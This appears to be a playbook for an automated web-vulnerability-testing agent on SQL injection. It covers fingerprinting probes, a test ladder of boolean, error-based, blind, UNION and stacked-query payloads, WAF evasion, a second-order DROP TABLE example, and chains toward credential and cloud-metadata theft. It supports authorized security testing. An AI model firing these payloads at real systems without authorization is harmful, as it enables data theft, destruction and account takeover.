---
name: sql_injection
description: SQLi against identifier sinks, second-order report queries, error-based extraction, and WAF body-size gaps
class: sqli
tier: core
display_name: SQL Injection (SQLi - Blind, Error-based, Time-based, In-band)
cwe:
- 89
- 564
- 943
keywords:
- sqli
- sql injection
- sql_injection
- database injection
- blind sql
- time-based sql
- boolean-based sql
- union select
closure: every reachable query sink shows parameterization or allowlisting under boolean- and time-based differentials, or injection is proven with a working PoC
---
# SQL Injection (SQLi)

## When this applies

- A parameter selects *structure*, not a value: `sort`, `order_by`, `dir`, `limit`, `offset`, `group`, `fields`, `include`, `expand`, `table`, `report_id`.
- Array-shaped input joined into an `IN (...)` list, a `VALUES (...)` tuple, or a multi-row `INSERT`.
- GraphQL arguments, saved-search DSLs, filter builders, and low-code "query" widgets that compile JSON into SQL.
- Values stored now and read later by a different component: company name on an invoice PDF, address in a nightly export, CSV cell in a scheduled report, tag in an audit log.
- ORM escape hatches visible in JS source maps or error traces: `$queryRawUnsafe`, `sequelize.literal`, `.extra(where=)`, `text(f"...")`, `knex.raw`, TypeORM `.where("x = " + v)`.
- Warehouse/serverless SQL the ORM never touches: Athena, BigQuery, Snowflake, ClickHouse, Presto, Databricks.

## Mature-program reality

Login-form `' OR 1=1--` has been parameterized out of existence since roughly 2015. What still pays in 2024-2026:

1. **Identifiers cannot be bound.** Column names, table names, sort direction, and `LIMIT` values have no placeholder in any driver. Every ORM therefore either allowlists them or concatenates them. The allowlist is frequently a `switch` with a `default:` that falls through to raw, or a `startswith` check, or a regex that permits `[a-z_,(). ]`.
2. **Second-order in report/export code.** The write path is parameterized; the read path is a `String.format` inside a background job written by a different team in 2019 and never scanned, because the scanner only sees HTTP.
3. **JSON/JSONB key interpolation.** `data->>'` + key + `'` and `json_extract(meta, '$.` + key + `')` are string concatenations that look like structured access.
4. **Dialect edges the ORM hides.** `ORDER BY (SELECT ...)` is legal in MySQL and Postgres; `LIMIT` accepts expressions in both; `NULLIF` and `CASE` turn an identifier slot into a boolean oracle.
5. **WAF body-size truncation.** CRS covers the 2019 payload corpus well. The durable gap is that the WAF inspects a bounded prefix of the body and the sink parses all of it.

Managed Postgres/MySQL/RDS: superuser primitives are gone. `COPY ... TO PROGRAM`, `xp_cmdshell`, and `INTO OUTFILE` are not the play. Cross-tenant row reads and auth decisions are.

## Fingerprint first

Two requests, no payloads that a WAF flags:

| Probe | Answer | Implication |
|---|---|---|
| `?id=1'` vs `?id=1` | 500 with `syntax error at or near` / `unterminated quoted string` | Error channel open; skip blind, go error-based |
| `?id=2-1` vs `?id=1` | identical body | Numeric context, no quotes needed — cheapest possible class |
| `?sort=id` then `?sort=id,(SELECT 1)` | 200 and order changes (or error naming a subquery) | Identifier injection in `ORDER BY` |
| `?id=1 AND 1=1` | 403 | WAF parses SQL; one evasion pass is justified |
| `?id=1 AND 1=1` | 200, same as baseline | No WAF on this route; spend budget on the oracle, not evasion |
| `?id=1/*` vs `?id=1--` vs `?id=1#` | which one returns baseline | Comment syntax → engine family |

Dialect tells that cost one request each: `SELECT @@version` (MySQL/MSSQL), `SELECT version()` (PG), `SELECT sqlite_version()` (SQLite), `SELECT banner FROM v$version` (Oracle). `/*!50000SELECT*/` executes on MySQL and is an inert comment on Postgres — a reliable engine discriminator even where CRS blocks it as a bypass.

## Test ladder

**Rung 1 — numeric arithmetic (1 request).** `id=2-1`, `id=1*1`, `id=0x1`. Oracle: same row as `id=1`. Proves unquoted numeric context and that the value is not string-cast upstream. If `2-1` returns nothing, the param is quoted — go to rung 2.

**Rung 2 — closure enumeration (4 requests).** `1'-- -`, `1"-- -`, `1')-- -`, `1'))-- -`. Oracle: response body equals the `id=1` baseline. Exactly one closure should work; two working closures means the input is being normalized and you are probably looking at a false positive. Stop when all four error identically — the sink is likely parameterized.

**Rung 3 — 3-way boolean (3 requests).** Baseline `id=1`; true `id=1' AND '1'='1`; false `id=1' AND '1'='2`. Feed all three to `verify_boolean_differential`. Oracle: `R_true ≈ R_base ≠ R_false`. If `R_false == R_true`, the value is cast to int or the query is parameterized — stop, do not grind closures.

**Rung 4 — identifier injection (the mature-program rung).** Most surviving SQLi is here, because no driver can bind an identifier.

```
sort=(CASE WHEN (1=1) THEN id ELSE name END)          -- order flips = boolean oracle
sort=IF(1=1,id,name)                                   -- MySQL shorthand
sort=id,(SELECT 1)                                     -- subquery accepted?
sort=id,(SELECT CASE WHEN (1=1) THEN 1 ELSE 1/0 END)   -- error oracle, no data needed
limit=1 OFFSET (SELECT CASE WHEN (1=1) THEN 0 ELSE (SELECT 1/0) END)
```

Oracle for the `CASE` form: the first row of the result set changes between the `1=1` and `1=2` variants while status and length stay identical. That is a boolean oracle over an identifier slot, and it is usually unlogged and unrate-limited because no scanner tests it.

**Rung 5 — error-based extraction (1 request per value).** Cheapest full read when the error channel is open. Always cheaper than blind at 7 requests per character.

| Engine | Payload fragment |
|---|---|
| PostgreSQL | `AND 1=CAST((SELECT current_database()) AS int)` |
| MySQL | `AND extractvalue(1,concat(0x7e,(SELECT version())))` |
| MSSQL | `AND 1=CONVERT(int,@@version)` |
| Oracle | `AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))` |
| SQLite | `AND 1=CAST((SELECT sqlite_version()) AS int)` — no error text; use boolean |

On Postgres, `CAST(... AS int)` is the most reliable because it works inside `WHERE`, `ORDER BY`, and `HAVING` without a subquery slot.

**Rung 6 — UNION (only when rows reflect).** Column count by binary search on `ORDER BY n`, not linear. Then type-map with `NULL`, `'a'`, `1` one position at a time. Neutralize the original `ORDER BY` first (`-- -` or wrap). `UNION SELECT` in an `ORDER BY` sink needs the payload to terminate the sort clause, which is why identifier sinks are usually blind rather than in-band.

**Rung 7 — blind binary extraction.** `ASCII(SUBSTR((SELECT ...),n,1)) > 127` — 7 requests per character, not 94. Target one named secret with a known prefix: a reset token, an API key, a session id. Extracting `users` row by row is not a finding and is a DoS.

**Rung 8 — stacked queries.** `; SELECT pg_sleep(5)--` works over JDBC and PDO with `MYSQL_ATTR_MULTI_STATEMENTS`; it fails on `mysqli_query` and most prepared statements. A working stack is worth more than a boolean, because it enables `INSERT`/`UPDATE` and therefore stored second-order payloads.

### Non-obvious techniques

- **Second-order through an export.** Register `acme'); DROP TABLE x;--` as a company name (write path is safe), then trigger the invoice/CSV/PDF job and diff the *export* against a control account. The write request is your control; the export is the probe. Scanners never see this because the payload and the sink are days apart and on different hosts.
- **`IN`-list injection.** `ids=1,2,3` interpolated as `IN ('1','2','3')` breaks on `ids=1') OR 1=1--`. Distinguish from a real array bind by sending `ids=1,2` and `ids=2,1` — if the result order follows input order, it is string-joined.
- **JSONB key interpolation.** `?filter[meta.status]=active` compiled into `meta->>'status'` becomes injectable at the key: `filter[meta.status']=x` yields `meta->>'status''=x'`. Watch for a 500 that names `jsonb`.
- **`LIKE` count oracle.** `q=a%` vs `q=b%` returning different `total` counts gives existence tests without extraction — enough to prove cross-tenant data presence when you cannot read it.
- **Heavy-query timing control.** MySQL 8 `information_schema` queries are genuinely slow. A `SLEEP` probe that "works" against a table-scan baseline is a false positive. Baseline with an equally expensive benign predicate.

### Stop rules

- All four closures error, `1=1`/`1=2` identical, `SLEEP(5)` returns in baseline time → parameterized. Stop; do not try a fifth encoding.
- WAF 403 only on `AND 1=1` but 200 on `AND 2=2` → the rule is a tautology signature, not a SQL parser. One evasion attempt, then move on.
- `ORDER BY` accepts `(SELECT 1)` but the response never changes → the sort is applied in the application layer after fetch. Not SQLi.

## Verification discipline

- **Baseline** is the unmodified request, sampled 3× to establish body length, row count, and latency median.
- **Control** is always the false predicate (`1=2`) and `SLEEP(0)`. A timing claim without a zero-delay control is not a finding.
- Timing: require median delta ≥ 4 s, p95 separation, and the 0 s control back at baseline. One slow response is GC, a cold cache, or a table lock.
- Boolean: the false response must differ from baseline in the same dimension the true response matches. Status-only differences are weak; body length, row count, or a named field is strong.
- Second-order: both exchanges required — the store and the trigger — plus the time gap that proves the job ran between them.
- Auth bypass: show a session or JWT minted for a principal you do not control, or a 200 on a page that requires auth. A 302 on the login POST proves nothing.
- Never file on `version()` alone. Pair it with a row you should not see (cross-tenant) or an authorization decision that flipped.

## Evidence to file

- Exchange IDs for baseline, true, false, sleep, and sleep-0 (`http_exchange_ids`).
- The exact closure: quote count and comment style.
- The extracted value and the query context it came from (column, table, tenant).
- For second-order: write exchange, trigger exchange, and the interval between them.
- Principal pair when the impact is cross-tenant: `register_principal` for both, then `replay_across_principals` to show the same query returns another tenant's row.
- Timing as a distribution table (n, median, p95), never a single number.

## Dead ends

- `' OR '1'='1` on a JSON login — parameterized everywhere that matters.
- `INTO OUTFILE` to webroot — `secure_file_priv` has defaulted to a non-web directory since MySQL 5.7.
- `xp_cmdshell` — disabled by default since SQL Server 2005 and needs sysadmin to re-enable.
- `COPY ... TO PROGRAM` — superuser or `pg_execute_server_program`; RDS, Aurora, and Cloud SQL deny it.
- `LOAD_FILE` — requires `FILE` privilege and a permissive `secure_file_priv`, Windows UNC only for OOB.
- Case mixing, `/**/` slicing, `%0a` whitespace — CRS normalizes comments and whitespace before matching.
- `information_schema` as the opening move — noisy, logged, and the first thing a WAF blocks. `pg_catalog.pg_class`/`pg_attribute`, `sys.objects`/`sys.columns`, `all_tables`/`all_tab_columns`, `sqlite_master` are quieter and usually unblocked.
- Blind-extracting an entire table — that is a DoS with a report attached.
- `sqlmap --level 5 --risk 3` — the target has seen this traffic shape for a decade; it burns the source IP and finds nothing the ladder above would miss.

## Chain opportunities

| Primitive (`record_primitive`) | Chains into |
|---|---|
| `sqli_boolean` / `sqli_timing` on a tenant-scoped query | cross-tenant read → IDOR-equivalent impact without an IDOR |
| `sqli_auth_bypass` | admin session → `broken_function_level_authorization` on admin-only API |
| `sqli_union_read` on a users table | reset-token or session-id harvest → `account_takeover` |
| `sqli_stacked_write` | stored XSS in an admin panel, SSTI in a template column, deserialization of a serialized column |
| `sqli_error_read` of `pg_read_file` / `LOAD_FILE` | arbitrary file read → `.env` → cloud credentials → `ssrf` to metadata |

Record the primitive with the parameter and the exact closure so `synthesize_attack_chains` can reuse it without re-probing. A boolean on `sort=` is worth recording even at zero direct impact: it is the pivot that turns an export job into a credential dump.
